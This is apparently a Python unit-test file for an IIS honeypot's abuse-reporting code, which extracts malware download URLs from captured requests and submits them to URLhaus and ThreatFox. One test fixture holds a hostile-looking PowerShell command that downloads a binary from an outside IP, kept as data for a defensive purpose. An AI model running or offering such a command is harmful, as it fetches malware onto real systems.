import importlib.util
import json
import pathlib
import tempfile
import unittest

spec = importlib.util.spec_from_file_location(
    "iis_honeypot", pathlib.Path(__file__).with_name("iis-honeypot.py")
)
module = importlib.util.module_from_spec(spec)
spec.loader.exec_module(module)


class FakeLog:
    def __init__(self):
        self.events = []

    def write(self, event, **kwargs):
        self.events.append(event)


class AbuseChReportingTests(unittest.TestCase):
    def test_extracts_download_url_and_excludes_scanner_url(self):
        urls = module.download_urls(
            "/(X(A))/payload",
            [
                ("User-Agent", "CensysInspect/1.1 (+https://about.censys.io/)"),
                ("X-Cmd", "powershell DownloadFile http://160.119.71.127/bins/win.exe"),
            ],
            b"",
        )
        self.assertEqual(urls, ["http://160.119.71.127/bins/win.exe"])

    def test_submits_urlhaus_and_threatfox_once(self):
        calls = []

        def fake_api(url, *, method, headers, data=None):
            calls.append((url, headers, json.loads(data)))
            if "urlhaus" in url:
                return 200, b"ok"
            return 200, json.dumps({
                "query_status": "ok",
                "data": {"ok": ["http://160.119.71.127/bins/win.exe"]},
            }).encode()

        original = module.api_request
        module.api_request = fake_api
        try:
            with tempfile.TemporaryDirectory() as tmp:
                log = FakeLog()
                reporter = module.Reporter({
                    "enabled": True, "dedup": 86400,
                    "abuseipdb": "", "spamhaus": "", "otx": "",
                    "abusech": "test-key",
                    "abusech_state": str(pathlib.Path(tmp) / "state.json"),
                }, log)
                reporter._abusech(
                    "91.92.47.16", "nemesiis",
                    "http://160.119.71.127/bins/win.exe",
                )
                reporter._abusech(
                    "91.92.47.16", "nemesiis",
                    "http://160.119.71.127/bins/win.exe",
                )
        finally:
            module.api_request = original
        self.assertEqual(len(calls), 2)
        self.assertEqual(calls[0][2]["submission"][0]["threat"], "malware_download")
        self.assertEqual(calls[1][2]["malware"], "unknown")
        self.assertEqual(calls[1][2]["is_compromised"], "False")
        self.assertEqual([e["status"] for e in log.events], ["ok", "ok"])


if __name__ == "__main__":
    unittest.main()
